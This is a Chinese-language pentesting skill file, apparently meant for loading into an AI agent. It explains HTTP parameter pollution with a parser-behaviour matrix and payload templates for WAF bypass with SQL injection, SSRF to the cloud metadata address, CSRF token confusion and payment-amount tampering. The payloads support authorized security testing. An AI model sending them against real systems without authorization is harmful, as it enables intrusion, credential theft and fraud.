---
name: http-parameter-pollution
description: >-
  HTTP 参数污染（HPP）：重复的查询/请求体键会被服务器、代理、WAF 和应用框架以不同方式解析。当过滤器与应用层对哪个值生效存在分歧时使用，可实现绕过、SSRF 第二 URL、逻辑滥用或 CSRF token 混淆。
---

# SKILL：HTTP 参数污染（HPP）

> **AI 加载指令**：对**完整请求路径**建模：浏览器 → CDN/WAF → 反向代理 → 应用框架 → 业务代码。重复键（`a=1&a=2`）在 HTTP 层面并不是错误；每一跳可能选择第一个、最后一个、合并或转为数组。当 WAF 与应用存在分歧，或内部 HTTP 客户端重建查询字符串时测试 HPP。路由说明：当同一参数多次出现，或 WAF/后端栈存在差异时，使用第 1 节矩阵测试 first/last/merge 假设，然后设计第 3 节的场景链。

## 0. 快速开始

**假设**：**安全检查**读取参数的一次出现，而**操作**读取另一次出现。

### 首轮 payload

```text
id=1&id=2
id=1&id=1%20OR%201=1
url=https://legit.example&id=https://evil.example
amount=1&amount=9999
csrf=TOKEN_A&csrf=TOKEN_B
user=alice&user=admin
```

### 请求体变体（针对 POST 重复）

```text
application/x-www-form-urlencoded
id=1&id=2

multipart/form-data
------boundary
Content-Disposition: form-data; name="id"
1
------boundary
Content-Disposition: form-data; name="id"
2
```

### 快速方法

1. 使用基线 `a=1&a=2` 对**前端**栈（CDN/WAF）与**源站**（语言/框架）进行指纹识别。
2. 发送**两种**顺序：`a=1&a=2` 与 `a=2&a=1`（某些解析器对顺序敏感）。
3. 如果是 JSON：测试**重复键**与 Content-Type 混淆（见第 2 节）。

---

## 1. 服务器行为矩阵

典型默认行为——**务必确认**；中间件和自定义解析器会覆盖这些行为。

| 技术 | 行为 | 示例：`a=1&a=2` |
|---|---|---|
| PHP / Apache (`$_GET`) | 最后一次出现 | `a=2` |
| ASP.NET / IIS | 通常以逗号连接（全部） | `a=1,2` |
| JSP / Tomcat（servlet 参数） | 第一次出现 | `a=1` |
| Python / Django (`QueryDict`) | 最后一次出现 | `a=2` |
| Python / Flask (`request.args`) | 第一次出现 | `a=1` |
| Node.js / Express (`req.query`) | 值数组 | `a=['1','2']`（形态可能随解析器版本而异） |
| Perl / CGI | 第一次出现 | `a=1` |
| Ruby / Rack (Rack::Utils) | 最后一次出现 | `a=2` |
| Go `net/http` (`ParseQuery`) | 第一次出现 | `a=1` |

**为什么重要**：**IIS** 上的 WAF 可能看到 `1,2`，而 PHP 后端只收到 `2`——若代理做归一化，也可能相反。

---

## 2. PAYLOAD 模式

### 2.1 基础重复键

```http
GET /api?q=safe&q=evil HTTP/1.1
```

### 2.2 数组风格（PHP / 某些框架）

```http
GET /api?id[]=1&id[]=2 HTTP/1.1
```

### 2.3 数组 + 标量混合

```http
GET /api?item[]=a&item=b HTTP/1.1
```

### 2.4 编码的 & 符号（解析器差异）

```text
# Literal & inside a value vs new pair — depends on decoder
param=value1%26other=value2
param=value1&other=value2
```

### 2.5 嵌套 / 方括号键

```http
GET /api?user[name]=a&user[role]=user&user[role]=admin HTTP/1.1
```

### 2.6 JSON 重复键

```json
{"test":"user","test":"admin"}
```

许多解析器保留**最后**一个键；有些保留**第一个**。JavaScript `JSON.parse` 保留最后一个重复键。

---

## 3. 攻击场景

### 3.1 HPP + WAF 绕过

**模式**：WAF 检查**第一个**值；应用使用**最后**一个值。

```text
id=1&id=1%20UNION%20SELECT%20...
```

还可尝试：JSON 字段中的良性值在查询字符串中重复，前提是网关以不同方式合并来源。

### 3.2 HPP + SSRF

**模式**：校验器读取**安全** URL；抓取器读取**内部/恶意** URL。

```text
url=https://allowed.cdn.example/&url=http://169.254.169.254/
```

确认哪个组件（库还是应用）消费哪一次出现。

### 3.3 HPP + CSRF

**模式**：重复 anti-CSRF token，使一个副本满足解析器 A，另一个副本满足解析器 B。

```text
csrf=LEGIT&csrf=IGNORED_OR_ALT
```

仅在具有明确状态变更目标的**已授权** CSRF 评估中使用。

### 3.4 HPP + 业务逻辑（例如支付）

```text
amount=1&amount=5000
quantity=1&quantity=-1
price=9.99&price=0.01
```

与**竞态条件**或**服务端舍入**结合以获得更高影响；单独的 HPP 通常需要各层之间存在分裂解释。

---

## 4. 工具

| 工具 | 使用方法 |
|---|---|
| **Burp Suite** | Repeater：在原始查询/请求体中构造重复键；使用 Param Miner / 扩展查找隐藏参数；比较响应以判断采用 `first` 还是 `last` 解释 |
| **OWASP ZAP** | 手动请求编辑器；自动化扫描可能不会深入模糊测试 HPP——优先使用手工变体 |
| **自定义脚本** | 构造精确的原始 HTTP（保留顺序）——某些客户端会归一化重复项 |

**提示**：如果你控制测试环境，在应用端记录**原始**查询字符串；某些框架只暴露“胜出”的值，而日志会显示完整字符串。

---

## 5. 决策树

```text
                    +-------------------------+
                    | Duplicate param name    |
                    | same request            |
                    +------------+------------+
                                 |
              +------------------+------------------+
              |                                     |
       +------v------+                       +------v------+
       | Single app  |                       | WAF / CDN / |
       | layer only  |                       | proxy chain |
       +------+------+                       +------+------+
              |                                     |
    +---------v---------+                 +---------v---------+
    | Read framework    |                 | Map each hop:     |
    | docs + test       |                 | first/last/join/  |
    | a=1&a=2 vs swap   |                 | array             |
    +---------+---------+                 +---------+---------+
              |                                     |
              +------------------+------------------+
                                 |
                          +------v------+
                          | Pick attack |
                          | template    |
                          +------+------+
                                 |
         +-----------+-----------+-----------+-----------+
         |           |           |           |           |
    +----v----+ +----v----+ +----v----+ +----v----+ +----v----+
    | WAF vs  | | SSRF    | | CSRF    | | Logic   | | JSON    |
    | app     | | split   | | token   | | numeric | | dup key |
    | value   | | URL     | | confuse | | fields  | | parsers |
    +---------+ +---------+ +---------+ +---------+ +---------+
```

---

**安全与范围**：HPP 测试可能改变服务器状态（支付、账户设置）。仅在**明确授权**的场景中运行，使用限定范围的账户，并在发起高影响请求前记录解析器行为。
